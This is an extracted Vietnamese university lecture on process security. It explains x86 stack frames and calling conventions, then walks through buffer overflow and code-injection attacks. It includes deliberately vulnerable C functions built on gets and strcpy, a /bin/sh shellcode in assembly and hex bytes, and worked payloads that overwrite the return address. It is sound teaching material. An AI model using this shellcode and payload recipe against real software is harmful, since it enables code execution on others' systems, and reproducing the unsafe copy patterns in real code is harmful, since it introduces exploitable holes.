# Bai07.An_toan_tien_trinh.pdf

- doc_id: `is-lec-b07`
- nguồn: `information-security/lectures/Bai07.An_toan_tien_trinh.pdf`
- loại: slides
- số trang: 54
- origin: extracted (tự động, nguyên văn)


## Trang 1 — An toàn cho tiến trình
<a id="p1"></a>

1
Bài 7.
An toàn cho tiến trình
1
Nội dung
- Lỗ hổng tràn bộ đệm (Buffer Overflow)
- Lỗ hổng tràn số nguyên
- Lỗ hổng xâu định dạng
- Cơ bản về lập trình an toàn
2
1
2


![is-lec-b07 trang 1](../assets/is-lec-b07/p0001.webp)


## Trang 2 — 2023 CWE Top 25
<a id="p2"></a>

2
2023 CWE Top 25
- Danh sách 25 lỗ hổng phần mềm nguy hiểm nhất:
3 trong số Top 10 là dạng lỗ hổng truy cập bộ nhớ
- +1 lỗ hổng liên quan: CWE-20
3
Nguồn: https://cwe.mitre.org
1. Tổng quan về tiến trình (nhắc lại)
Bùi Trọng Tùng,
Viện Công nghệ thông tin và Truyền thông,
Đại học Bách khoa Hà Nội
4
3
4


![is-lec-b07 trang 2](../assets/is-lec-b07/p0002.webp)


## Trang 3 — Tiến trình(process) là gì?
<a id="p3"></a>

3
Tiến trình(process) là gì?
- Tiến trình(process) ≠ chương trình(program)
- Là chương trình đang được thực hiện
- Các tài nguyên tối thiểu của tiến trình:
- Vùng nhớ được cấp phát
- Con trỏ lệnh(Program Counter)
- Các thanh ghi của CPU
- Khối điều khiển tiến trình(Process Control Block-
PCB): Cấu trúc chứa thông tin của tiến trình
5
Cấp phát bộ nhớ cho tiến trình ntn?
6
RAM
(Physical Memory)
HDD
Program A
Program B
Program C
Process A
Process B
Process C
OS
Virtual memory
Process A
Bộ chuyển
đổi địa chỉ
(OS + CPU)
5
6


![is-lec-b07 trang 3](../assets/is-lec-b07/p0003.webp)


## Trang 4 — Bộ nhớ của tiến trình(Linux 32-bit)
<a id="p4"></a>

4
Bộ nhớ của tiến trình(Linux 32-bit)
7
0xffffffff
Lợi ích:
- Cách ly: Hai tiến trình
truy cập với địa chỉ
giống nhau trên bộ
nhớ ảo của nó nhưng
truy cập tới ô nhớ
khác nhau trên bộ
nhớ vật lý
- Tối thiểu hóa quyền:
HĐH kiểm soát để
tiến trình chỉ truy cập
được vào bộ nhớ của
nó
- Tiến trình coi bộ nhớ
thuộc toàn bộ sở hữu
của nó
- Thực tế đây là bộ nhớ
ảo với địa chỉ ảo, sẽ
được HĐH/CPU ánh
xạ sang địa chỉ vật lý
0x00000000
Bộ nhớ của tiến trình(x86 32-bit)
8
0xffffffff
0x00000000
Unused
0x08048000
Kernel
0xc0000000
Text
Data
BSS
Heap
Stack
Xác định ở thời
điểm biên dịch
Thay đổi khi
thực thi
Thiết lập khi tiến
trình bắt đầu
Không gian địa chỉ
của thiết bị vào-ra
cmdline & env
Được quản lý trong tiến trình bởi
các hàm cấp phát bộ nhớ động
(malloc, calloc)
Mở rộng để lưu trữ dữ liệu
khi thực hiện lời gọi hàm
7
8


![is-lec-b07 trang 4](../assets/is-lec-b07/p0004.webp)


## Trang 5 — Giới thiệu chung về kiến trúc x86
<a id="p5"></a>

5
Giới thiệu chung về kiến trúc x86
- Sử dụng kiến trúc tập lệnh CISC
- Mã lệnh có độ dài 1-16 byte
- Tài liệu tập lệnh: 5000 trang
- Little-edian: byte có ý nghĩa thấp được ghi trên ô nhớ có địa chỉ thấp
- Tập thanh ghi x86:
- EAX, EBX, ECX, EDX, ESI, EDI: Thanh ghi đa mục đích
- ESP: Thanh ghi con trỏ stack
- EBP: Thanh ghi con trỏ cơ sở
- EIP: Thanh ghi con trỏ lệnh
9
Cú pháp trên x86
- %: Lấy giá trị trong thanh ghi.
- Ví dụ: %ebp, %esp, %eip
- $: Giá trị hằng trực tiếp.
- Ví dụ: $1, $0x01
- (): Truy cập ô nhớ theo độ lệch.
- Ví dụ: 8(%ebp) truy cập ô nhớ nằm ở vị trí 8 byte phía sau địa chỉ ở trong thanh ghi EBP
- Lệnh Assembly
- Ví dụ: add $0x8, %ebx
- Mã giả: EBX = EBX + 0x8
- Ví dụ: xor 4(%esi), %eax
- Mã giả: EAX = EAX ^ *(ESI + 4)
10
Opcode Source Destination
9
10


![is-lec-b07 trang 5](../assets/is-lec-b07/p0005.webp)


## Trang 6 — Stack frame
<a id="p6"></a>

6
Stack frame
- Stack frame: vùng nhớ trên
stack được tạo ra để lưu trữ dữ
liệu cho một lời gọi hàm:
- Tham số
- Biến cục bộ
- Địa chỉ trả về
- Stack bắt đầu ở địa chỉ cao và
tăng trưởng về địa chỉ thấp
- Lưu trữ số nguyên: little-edian
- Lưu trữ mảng: từ ô có địa chỉ thấp đến địa chỉ cao
- Các con trỏ tham chiếu tới
stack frame:
- EBP(base pointer): trỏ vào đáy stack frame
- ESP(stack pointer): trỏ vào đỉnh stack frame
11
...
...
...
...
EBP
ESP
Địa chỉ cao
Địa chỉ thấp
push
- Thêm một phần tử vào
stack
- Giảm giá trị của ESP để cấp
thêm bộ nhớ cho stack
- Cất giá trị vào đỉnh stack(ô
nhớ có địa chỉ thấp nhất)
- Ví dụ: giá sử thanh ghi
EAX có giá trị là
0xcafef00d
12
EBP
ESP
Trước khi thực
hiện lệnh
Sau khi thực
hiện lệnh
EBP
ESP 0xcafef00d
push %eax
11
12


![is-lec-b07 trang 6](../assets/is-lec-b07/p0006.webp)


## Trang 7 — pop
<a id="p7"></a>

7
pop
- Xóa phần tử ở đỉnh stack
- Cất giá trị ở đỉnh stack(ô
nhớ có địa chỉ thấp nhất) vào
thanh ghi
- Tăng giá trị của ESP để thu
hồi ô nhớ
- Ví dụ: sau lệnh pop, thanh
ghi EAX có giá trị là
0xcafef00d
13
EBP
ESP
Trước khi thực
hiện lệnh
Sau khi thực hiện
lệnh
EBP
ESP 0xcafef00d
pop %eax
Lời gọi hàm trong x86
14
void caller() {
callee(1, 2)
return;
}
Hàm gọi
int callee(int arg1, int arg2) {
char loc1[4];
int loc2;
...
return 0;
}
Hàm được gọi
void caller() {
callee(1, 2)
return;
}
Hàm gọi
Hàm gọi(caller) gọi hàm
được gọi (callee)
Hàm được gọi thực thi, sau đó
trả điều khiển về cho hàm gọi
Trước khi gọi hàm Hàm được gọi thực thi Sau khi hàm được gọi trả về
13
14


![is-lec-b07 trang 7](../assets/is-lec-b07/p0007.webp)


## Trang 8 — Quy ước gọi hàm trong x86
<a id="p8"></a>

8
Quy ước gọi hàm trong x86
- Mô tả cách thức hệ thống xử lý lời gọi hàm
- Thứ tự truyền tham số
- Các tham số được đẩy vào stack theo thứ tự ngược với khai báo ở đầu hàm
- Trả về kết quả
- Giá trị trả về được gán cho thanh ghi EAX
- Thao tác trên thanh ghi: thanh ghi có 2 loại
- Caller-saved: thanh ghi mà hàm được gọi có thể ghi đè lên, bao gồm EAX, ECX, EDX
- Callee-saved: thanh ghi mà hàm được gọi không thay đổi giá trị khi trả về, bao gồm các thanh ghi còn lại
15
Lời gọi hàm trong x86
- Khi lời gọi hàm được thực hiện, một stack frame mới được tạo ra
- Các thanh ghi ESP, EBP dịch chuyển để thao tác trên stack frame mới
- Thanh ghi EIP dịch chuyển tới mã thực thi của hàm được gọi
- Dịch chuyển = Thay đổi giá trị của thanh ghi để trỏ tới ô nhớ mới
- Khi trả về từ hàm được gọi, các thanh ghi ESP, EBP, EIP khôi phục lại giá trị cũ(trước khi gọi hàm)
16
caller code
callee code
caller code
callee code
caller code
callee code
EBP
ESP
Trước khi gọi
hàm
EIP
Stack Code
EBP
ESP
Trong khi hàm
được gọi thực thi
EIP
Stack Code
Sau khi hàm
được gọi trả về
EBP
ESP
EIP
Stack Code
15
16


![is-lec-b07 trang 8](../assets/is-lec-b07/p0008.webp)


## Trang 9 — Ví dụ
<a id="p9"></a>

9
Ví dụ
17
caller:
...
push $2
push $1
call callee
add $8, %esp
...
callee:
push %ebp
mov %esp, %ebp
sub $8, %esp
mov $0, %eax
mov %ebp, %esp
pop %ebp
ret
Mã nguồn C
Mã được dịch sang
Assembly
void caller() {
...
callee(1, 2)
return;
}
int callee(int arg1, int arg2) {
char loc1[4];
int loc2;
...
return 0;
}
Ví dụ
- Con trỏ EBP và
ESP đang trỏ vào
stack frame của
hàm gọi
- Con trỏ EIP trỏ
vào lệnh tiếp
theo sẽ được
thực thi
- Lệnh màu đỏ là
lệnh đang được
thực thi
18
caller:
...
push $2
push $1
call callee
add $8, %esp
...
callee:
push %ebp
mov %esp, %ebp
sub $8, %esp
…
mov $0, %eax
mov %ebp, %esp
pop %ebp
ret
void caller() {
...
callee(1, 2)
return;
}
int callee(int arg1, int arg2) {
char loc1[4];
int loc2;
...
return 0;
}
caller stack frame
EBP
ESP EIP
17
18


![is-lec-b07 trang 9](../assets/is-lec-b07/p0009.webp)


## Trang 10 — Ví dụ
<a id="p10"></a>

10
Ví dụ
1. Đẩy các tham số
vào stack theo thứ
tự ngược khi truyền
19
caller:
...
push $2
push $1
call callee
add $8, %esp
...
callee:
push %ebp
mov %esp, %ebp
sub $8, %esp
…
mov $0, %eax
mov %ebp, %esp
pop %ebp
ret
void caller() {
...
callee(1, 2)
return;
}
int callee(int arg1, int arg2) {
char loc1[4];
int loc2;
...
return 0;
}
caller stack frame
2
EBP
ESP EIP
Ví dụ
1. Đẩy các tham số
vào stack theo thứ
tự ngược khi truyền
20
caller:
...
push $2
push $1
call callee
add $8, %esp
...
callee:
push %ebp
mov %esp, %ebp
sub $8, %esp
…
mov $0, %eax
mov %ebp, %esp
pop %ebp
ret
void caller() {
...
callee(1, 2)
return;
}
int callee(int arg1, int arg2) {
char loc1[4];
int loc2;
...
return 0;
}
caller stack frame
2
1
EBP
EIP
ESP
19
20


![is-lec-b07 trang 10](../assets/is-lec-b07/p0010.webp)


## Trang 11 — Ví dụ
<a id="p11"></a>

11
Ví dụ
2. Lệnh call thực
hiện:
- Đẩy giá trị của EIP
(chứa địa chỉ lệnh
tiếp theo, sau lệnh
gọi hàm callee, của
caller) vào stack.
Giá trị EIP được lưu
này được gọi là RIP
(return instruction
pointer)
- Thay đổi EIP trỏ
vào lệnh của hàm
callee
21
caller:
...
push $2
push $1
call callee
add $8, %esp
...
callee:
push %ebp
mov %esp, %ebp
sub $8, %esp
…
mov $0, %eax
mov %ebp, %esp
pop %ebp
ret
void caller() {
...
callee(1, 2)
return;
}
int callee(int arg1, int arg2) {
char loc1[4];
int loc2;
...
return 0;
}
caller stack frame
2
1
RIP của callee
EBP
EIP
ESP
Ví dụ
Thực hiện các lệnh
mở đầu hàm để
thiết lập stack
frame cho hàm
callee
22
caller:
...
push $2
push $1
call callee
add $8, %esp
...
callee:
push %ebp
mov %esp, %ebp
sub $8, %esp
…
mov $0, %eax
mov %ebp, %esp
pop %ebp
ret
void caller() {
...
callee(1, 2)
return;
}
int callee(int arg1, int arg2) {
char loc1[4];
int loc2;
...
return 0;
}
caller stack frame
2
1
RIP của callee
EBP
EIP
ESP
21
22


![is-lec-b07 trang 11](../assets/is-lec-b07/p0011.webp)


## Trang 12 — Ví dụ
<a id="p12"></a>

12
Ví dụ
3. Cất giá trị hiện
tại của EBP vào
stack
- Giá trị được cất
giữ này được gọi
là SFP (saved
frame pointer)
- SFP được sử
dụng để khôi
phục lại giá trị
cho con trỏ EBP
khi hàm callee trả
về
23
caller:
...
push $2
push $1
call callee
add $8, %esp
...
callee:
push %ebp
mov %esp, %ebp
sub $8, %esp
…
mov $0, %eax
mov %ebp, %esp
pop %ebp
ret
void caller() {
...
callee(1, 2)
return;
}
int callee(int arg1, int arg2) {
char loc1[4];
int loc2;
...
return 0;
}
caller stack frame
2
1
RIP của callee
SFP của callee
EBP
EIP
ESP
Ví dụ
4. Dịch chuyển EBP
tới vị trí của ESP
24
caller:
...
push $2
push $1
call callee
add $8, %esp
...
callee:
push %ebp
mov %esp, %ebp
sub $8, %esp
…
mov $0, %eax
mov %ebp, %esp
pop %ebp
ret
void caller() {
...
callee(1, 2)
return;
}
int callee(int arg1, int arg2) {
char loc1[4];
int loc2;
...
return 0;
}
caller stack frame
2
1
RIP của callee
SFP của callee
EBP
EIP
ESP
23
24


![is-lec-b07 trang 12](../assets/is-lec-b07/p0012.webp)


## Trang 13 — Ví dụ
<a id="p13"></a>

13
Ví dụ
4. Dịch chuyển ESP
để tạo không gian
nhớ lưu trữ giá trị
của các biến cục bộ
25
caller:
...
push $2
push $1
call callee
add $8, %esp
...
callee:
push %ebp
mov %esp, %ebp
sub $8, %esp
…
mov $0, %eax
mov %ebp, %esp
pop %ebp
ret
void caller() {
...
callee(1, 2)
return;
}
int callee(int arg1, int arg2) {
char loc1[4];
int loc2;
...
return 0;
}
caller stack frame
2
1
RIP của callee
SFP của callee
loc1
loc2
EBP
EIP
ESP
Ví dụ
5. Thực thi hàm
callee
26
caller:
...
push $2
push $1
call callee
add $8, %esp
...
callee:
push %ebp
mov %esp, %ebp
sub $8, %esp
…
mov $0, %eax
mov %ebp, %esp
pop %ebp
ret
void caller() {
...
callee(1, 2)
return;
}
int callee(int arg1, int arg2) {
char loc1[4];
int loc2;
...
return 0;
}
caller stack frame
2
1
RIP của callee
SFP của callee
loc1
loc2
EBP
EIP
ESP
25
26


![is-lec-b07 trang 13](../assets/is-lec-b07/p0013.webp)


## Trang 14 — Ví dụ
<a id="p14"></a>

14
Ví dụ
6. Gán giá trị trả về
của hàm callee vào
thanh ghi EAX
27
caller:
...
push $2
push $1
call callee
add $8, %esp
...
callee:
push %ebp
mov %esp, %ebp
sub $8, %esp
…
mov $0, %eax
mov %ebp, %esp
pop %ebp
ret
void caller() {
...
callee(1, 2)
return;
}
int callee(int arg1, int arg2) {
char loc1[4];
int loc2;
...
return 0;
}
caller stack frame
2
1
RIP của callee
SFP của callee
loc1
loc2
EBP
EIP
ESP
Ví dụ
Thực hiện các lệnh
kết thúc hàm callee
để khôi phục giá trị
cho EBP và ESP trỏ
vào stack frame
của hàm caller
28
caller:
...
push $2
push $1
call callee
add $8, %esp
...
callee:
push %ebp
mov %esp, %ebp
sub $8, %esp
…
mov $0, %eax
mov %ebp, %esp
pop %ebp
ret
void caller() {
...
callee(1, 2)
return;
}
int callee(int arg1, int arg2) {
char loc1[4];
int loc2;
...
return 0;
}
caller stack frame
2
1
RIP của callee
SFP của callee
loc1
loc2
EBP
EIP
ESP
27
28


![is-lec-b07 trang 14](../assets/is-lec-b07/p0014.webp)


## Trang 15 — Ví dụ
<a id="p15"></a>

15
Ví dụ
7. Di chuyển con
trỏ ESP về vị trí của
EBP ~ xóa vùng
nhớ cấp phát cho
biến cục bộ
29
caller:
...
push $2
push $1
call callee
add $8, %esp
...
callee:
push %ebp
mov %esp, %ebp
sub $8, %esp
…
mov $0, %eax
mov %ebp, %esp
pop %ebp
ret
void caller() {
...
callee(1, 2)
return;
}
int callee(int arg1, int arg2) {
char loc1[4];
int loc2;
...
return 0;
}
caller stack frame
2
1
RIP của callee
SFP của callee
loc1
loc2
EBP
EIP
ESP
Ví dụ
7. Lấy ra giá trị SFP
ở đỉnh stack và gán
cho EBP
- EBP trỏ vào stack
frame của hàm
caller
- ESP tăng ~ xóa ô
nhớ chứa SFP
30
caller:
...
push $2
push $1
call callee
add $8, %esp
...
callee:
push %ebp
mov %esp, %ebp
sub $8, %esp
…
mov $0, %eax
mov %ebp, %esp
pop %ebp
ret
void caller() {
...
callee(1, 2)
return;
}
int callee(int arg1, int arg2) {
char loc1[4];
int loc2;
...
return 0;
}
caller stack frame
2
1
RIP của callee
SFP của callee
loc1
loc2
EBP
EIP
ESP
29
30


![is-lec-b07 trang 15](../assets/is-lec-b07/p0015.webp)


## Trang 16 — Ví dụ
<a id="p16"></a>

16
Ví dụ
8. Lệnh ret thực
hiện:
- Lấy ra giá trị RIP ở
đỉnh stack và gán cho
EIP, khi đó EIP trỏ vào
lệnh tiếp theo trong
hàm caller, sau lời gọi
hàm callee
- ESP tăng ~ xóa ô nhớ
chứa RIP
31
caller:
...
push $2
push $1
call callee
add $8, %esp
...
callee:
push %ebp
mov %esp, %ebp
sub $8, %esp
…
mov $0, %eax
mov %ebp, %esp
pop %ebp
ret
void caller() {
...
callee(1, 2)
return;
}
int callee(int arg1, int arg2) {
char loc1[4];
int loc2;
...
return 0;
}
caller stack frame
2
1
RIP của callee
SFP của callee
loc1
loc2
EBP
EIP
ESP
Ví dụ
9. Tăng giá trị ESP
để xóa giá trị các
tham số ra khỏi
stack. Lúc này,
stack đã khôi phục
về trạng thái trước
khi thực hiện lời gọi
hàm callee
32
caller:
...
push $2
push $1
call callee
add $8, %esp
...
callee:
push %ebp
mov %esp, %ebp
sub $8, %esp
…
mov $0, %eax
mov %ebp, %esp
pop %ebp
ret
void caller() {
...
callee(1, 2)
return;
}
int callee(int arg1, int arg2) {
char loc1[4];
int loc2;
...
return 0;
}
caller stack frame
2
1
RIP của callee
SFP của callee
loc1
loc2
EBP
EIP
ESP
31
32


![is-lec-b07 trang 16](../assets/is-lec-b07/p0016.webp)


## Trang 17 — 2. Tấn công tràn bộ đệm
<a id="p17"></a>

17
2. Tấn công tràn bộ đệm
33
Khái niệm
- Bộ đệm (Buffer): tập hợp liên tiếp các phần tử có kiểu dữ liệu xác định
- Ví dụ: Trong ngôn ngữ C/C++, xâu là bộ đệm của các ký tự
- Có thể hiểu theo nghĩa rộng: bộ đệm = vùng nhớ chứa dữ liệu
- Tràn bộ đệm (Buffer Overflow-BoF): Đưa dữ liệu vào bộ đệm nhiều hơn khả năng chứa của nó
- Lỗ hổng tràn bộ đệm: Không kiểm soát kích thước dữ liệu đầu vào.
- Tấn công tràn bộ đệm: Phần dữ liệu tràn ra khỏi bộ đệm làm thay đổi luồng thực thi của tiến trình.
- Dẫn tới một kết quả ngoài mong đợi
- Ngôn ngữ bị ảnh hưởng: C/C++
34
33
34


![is-lec-b07 trang 17](../assets/is-lec-b07/p0017.webp)


## Trang 18 — C/C++ vẫn rất phổ biến(2022)
<a id="p18"></a>

18
C/C++ vẫn rất phổ biến(2022)
35
Nguồn: IEEE Spectrum
Sự phổ biến của lỗ hổng Overflow
1213 1222
1677
1886
1724
7
6.67
8.27
7.52
5.93
0
1
2
3
4
5
6
7
8
9
0
200
400
600
800
1000
1200
1400
1600
1800
2000
2019 2020 2021 2022 2023
Số lỗ hổng
Sự phổ biến của lỗ hổng Overflow
Số lỗ hổng Tỉ lệ (%)
36
Nguồn: cvedetails.com
Overflow
35
36


![is-lec-b07 trang 18](../assets/is-lec-b07/p0018.webp)


## Trang 19 — Ví dụ về tràn bộ đệm
<a id="p19"></a>

19
Ví dụ về tràn bộ đệm
37
void func(char *arg1)
{
char buffer[4];
strcpy(buffer, arg1);
return;
}
int main()
{
char *mystr = “AuthMe!”;
func(mystr);
...
}
&arg1
00 00 00 00
buffer
SFP RIP
Địa chỉ cao
Địa chỉ thấp
Ví dụ về tràn bộ đệm
38
void func(char *arg1)
{
char buffer[4];
strcpy(buffer, arg1);
return;
}
int main()
{
char *mystr = “AuthMe!”;
func(mystr);
...
}
&arg1
A u t h
buffer
4d 65 21 00 RIP
M e ! \0
37
38


![is-lec-b07 trang 19](../assets/is-lec-b07/p0019.webp)


## Trang 20 — Ví dụ về tràn bộ đệm
<a id="p20"></a>

20
Ví dụ về tràn bộ đệm
39
void func(char *arg1)
{
char buffer[4];
strcpy(buffer, arg1);
return;
}
int main()
{
char *mystr = “AuthMe!”;
func(mystr);
...
}
&arg1
A u t h
buffer
4d 65 21 00 RIP
M e ! \0
pop %ebp %ebp = 0x0021654d
→SEGMENTATION FAULT
Tràn bộ đệm – Ví dụ khác
40
void func(char *arg1)
{
int authenticated = 0
char buffer[4];
strcpy(buffer, arg1);
if(authenticated){//privileged execution}
}
int main()
{
char *mystr = “AuthMe!”;
func(mystr);
...
}
Hàm được thực thi
như thế nào?
&arg1
A u t h
buffer
4d 65 21 00 RIP
M e ! \0
authenticated
SFP
39
40


![is-lec-b07 trang 20](../assets/is-lec-b07/p0020.webp)


## Trang 21 — Tràn bộ đệm – Ví dụ khác
<a id="p21"></a>

21
Tràn bộ đệm – Ví dụ khác
41
void func(char *arg1)
{
int authenticated = 0
char buffer[4];
strcpy(buffer, arg1);
if(authenticated){//privileged execution}
}
int main()
{
char *mystr = “AuthMe!”;
func(mystr);
...
}
Dữ liệu tràn ra khỏi bộ đệm có thể ghi đè vào các ô nhớ khác
Khai thác lỗ hổng tràn bộ đệm
- Lỗ hổng tràn bộ đệm cho phép kẻ tấn công truy cập
(read/write/execute) tùy ý vào vùng nhớ khác
- Phương thức khai thác phổ biến nhất: chèn mã nguồn thực thi (code injection)
- Ý tưởng
42
Malcode
00 00 00 00
Buffer overflow
SFP RIP &arg1 …
text
EIP EIP
X
41
42


![is-lec-b07 trang 21](../assets/is-lec-b07/p0021.webp)


## Trang 22 — Code Injection – Cách khai thác
<a id="p22"></a>

22
Code Injection – Cách khai thác
1. Tìm lỗ hổng an toàn bộ nhớ
2. Ghi mã độc vào một vùng nhớ nào đó
- Phải xác định được địa chỉ vùng nhớ mà mã độc được ghi vào
3. Ghi đè địa chỉ vùng nhớ chứa mã độc vào RIP
- Thông thường, từ việc khai thác 1 vị trí lỗi có thể đồng thời ghi mã độc và ghi đè RIP
4. Hàm có lỗ hổng trả về
5. Mã độc được thực thi
43
Code Injection – Ví dụ
44
gets bắt đầu ghi từ ô nhớ
này và có thể ghi đè tới bất kỳ
ô nhớ nào ở trên name, bao
gồm cả RIP!
void vulnerable(void) {
char name[20];
gets(name);
}
Giả sử kẻ tấn công muốn thực
thi lệnh được lưu trong vùng
nhớ bắt đầu ở địa chỉ
0xdeadbeef.
name
Kẻ tấn công đưa giá trị đầu
vào nào cho hàm gets?
Kẻ tấn công ghi giá trị nào vào
bộ nhớ? Giá trị được ghi bắt
đầu từ đâu?
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
RIP của vulnerable
SFP của vulnerable
name
name
name
name
name
RIP
SFP
43
44


![is-lec-b07 trang 22](../assets/is-lec-b07/p0022.webp)


## Trang 23 — Code Injection – Ví dụ
<a id="p23"></a>

23
Code Injection – Ví dụ
45
void vulnerable(void) {
char name[20];
gets(name);
}
name
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
'\x00'
'\xde'
'\xad'
'\xbe'
'\xef'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
RIP
SFP
- Đầu vào: 'A' * 24 +
'\xef\xbe\xad\xde’
- Ghi 24 byte vào name và SFP
- Ghi địa chỉ của lệnh muốn thực thi
vào RIP
- Làm cách nào để thực thi các
lệnh không nằm trong bộ nhớ?
- Sử dụng Shellcode
Shellcode
- Shellcode: mã độc được chèn vào bộ nhớ để khai thác lỗ hổng
- Tạo ra và thực thi lệnh shell của HĐH
- Đây là cách thức phổ biến nhất để thực thi mã độc
46
xor %eax, %eax
push %eax
push $0x68732f2f
push $0x6e69622f
mov %esp, %ebx
mov %eax, %ecx
mov %eax, %edx
mov $0xb, %al
int $0x80
0x31 0xc0 0x50 0x68
0x2f 0x2f 0x73 0x68
0x68 0x2f 0x62 0x69
0x6e 0x89 0xe3 0x89
0xc1 0x89 0xc2 0xb0
0x0b 0xcd 0x80
45
46


![is-lec-b07 trang 23](../assets/is-lec-b07/p0023.webp)


## Trang 24 — Code Injection – Ví dụ
<a id="p24"></a>

24
Code Injection – Ví dụ
47
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
RIP của vulnerable
SFP của vulnerable
name
name
name
name
name
name
RIP
SFP
void vulnerable(void) {
char name[20];
gets(name);
}
Giả sử SHELLCODE có độ dài 12 byte, địa chỉ của name là 0xbfffcd40.
Kẻ tấn công đưa giá trị đầu vào nào cho hàm gets?
Kẻ tấn công ghi giá trị nào vào bộ nhớ? Giá trị được ghi bắt đầu từ đâu?
0xbfffcd5c
0xbfffcd58
0xbfffcd54
0xbfffcd50
0xbfffcd4c
0xbfffcd48
0xbfffcd44
0xbfffcd40
Code Injection – Ví dụ
- Đầu vào: SHELLCODE +
'A' * 12 +
'\x40\xcd\xff\xbf'
- 12 bytes chứa shellcode
- 12 byte lấp đầy name và SFP
của vulnerable
- Địa chỉ của shellcode
- Có cách khác không?
- Nếu SHELLCODE có kích
thước lớn hơn 28 byte?
48
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
'\x00'
'\xbf'
'\xff'
'\xcd'
'\x40'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
SHELLCODE
SHELLCODE
SHELLCODE
name
RIP
SFP
0xbfffcd5c
0xbfffcd58
0xbfffcd54
0xbfffcd50
0xbfffcd4c
0xbfffcd48
0xbfffcd44
0xbfffcd40
void vulnerable(void) {
char name[20];
gets(name);
}
47
48


![is-lec-b07 trang 24](../assets/is-lec-b07/p0024.webp)


## Trang 25 — Code Injection – Ví dụ
<a id="p25"></a>

25
Code Injection – Ví dụ
- Nếu shellcode có kích thước lớn
thì đặt vào sau ô nhớ chứa RIP
- RIP = ?
- Ví dụ: 'A' * 24 +
'\x5c\xcd\xff\xbf' +
SHELLCODE
- 24 byte lấp đầy name và SFP
- 4 byte địa chỉ vùng nhớ chứa shellcode ghi đè vào ô nhớ chứa RIP
- Nội dung Shellcode
49
...
...
...
'\x00'
SHELLCODE
SHELLCODE
SHELLCODE
SHELLCODE
SHELLCODE
SHELLCODE
SHELLCODE
'\xbf'
'\xff'
'\xcd'
'\x5c'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
'A'
name
RIP
SFP
void vulnerable(void) {
char name[20];
gets(name);
}
0xbfffcd5c
Code Injection – Hệ quả
50
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
RIP của vulnerable
SFP của vulnerable
name
name
name
name
name
…
void vulnerable(void)
{
char name[20];
gets(name);
}
int main(void) {
vulnerable();
return 0;
}
vulnerable:
...
call gets
addl $4, %esp
movl %ebp, %esp
popl %ebp
ret
main:
...
call vulnerable
...
EIP
ESP
EBP
49
50


![is-lec-b07 trang 25](../assets/is-lec-b07/p0025.webp)


## Trang 26 — Code Injection – Hệ quả
<a id="p26"></a>

26
Code Injection – Hệ quả
51
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
'\x00'
(RIP) 0xbfffcd40
(SFP) 'AAAA'
(name) 'AAAA'
(name) 'AAAA'
(name) SHELLCODE
(name) SHELLCODE
(name) SHELLCODE
…
void vulnerable(void)
{
char name[20];
gets(name);
}
int main(void) {
vulnerable();
return 0;
}
vulnerable:
...
call gets
addl $4, %esp
movl %ebp, %esp
popl %ebp
ret
main:
...
call vulnerable
...
EIP
ESP
EBP
Đầu vào:
SHELLCODE + 'A' * 12
+ '\x40\xcd\xff\xbf'
?
Giá trị SFP (giá trị con trỏ EBP của hàm gọi) bị ghi đè bởi 'AAAA’, do đó SFP trỏ tới (thường là không hợp lệ) địa chỉ AAAA (0x41414141)
Code Injection – Hệ quả
52
void vulnerable(void)
{
char name[20];
gets(name);
}
int main(void) {
vulnerable();
return 0;
}
vulnerable:
...
call gets
addl $4, %esp
movl %ebp, %esp
popl %ebp
ret
main:
...
call vulnerable
...
EIP
ESP
EBP
Đầu vào:
SHELLCODE + 'A' * 12
+ '\x40\xcd\xff\xbf'
?
Giá trị RIP (giá trị này sẽ khôi phục cho con trỏ EIP khi hàm trả về để trỏ tới lệnh tiếp theo được thực thi) bị ghi đè bởi 0xbfffcd40, do đó RIP trỏ tới ô nhớ đầu tiên chứa shellcode
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
'\x00'
(RIP) 0xbfffcd40
(SFP) 'AAAA'
(name) 'AAAA'
(name) 'AAAA'
(name) SHELLCODE
(name) SHELLCODE
(name) SHELLCODE
…
51
52


![is-lec-b07 trang 26](../assets/is-lec-b07/p0026.webp)


## Trang 27 — Code Injection – Hệ quả
<a id="p27"></a>

27
Code Injection – Hệ quả
53
void vulnerable(void)
{
char name[20];
gets(name);
}
int main(void) {
vulnerable();
return 0;
}
vulnerable:
...
call gets
addl $4, %esp
movl %ebp, %esp
popl %ebp
ret
main:
...
call vulnerable
...
EIP
ESP
EBP
Đầu vào:
SHELLCODE + 'A' * 12
+ '\x40\xcd\xff\xbf'
?
Trả về từ hàm gets: dịch ESP lên 4 byte
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
'\x00'
(RIP) 0xbfffcd40
(SFP) 'AAAA'
(name) 'AAAA'
(name) 'AAAA'
(name) SHELLCODE
(name) SHELLCODE
(name) SHELLCODE
…
Code Injection – Ví dụ
54
void vulnerable(void)
{
char name[20];
gets(name);
}
int main(void) {
vulnerable();
return 0;
}
vulnerable:
...
call gets
addl $4, %esp
movl %ebp, %esp
popl %ebp
ret
main:
...
call vulnerable
...
EIP
ESP EBP
Đầu vào:
SHELLCODE + 'A' * 12
+ '\x40\xcd\xff\xbf'
?
Kết thúc hàm vulnerable: dịch ESP tới EBP
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
'\x00'
(RIP) 0xbfffcd40
(SFP) 'AAAA'
(name) 'AAAA'
(name) 'AAAA'
(name) SHELLCODE
(name) SHELLCODE
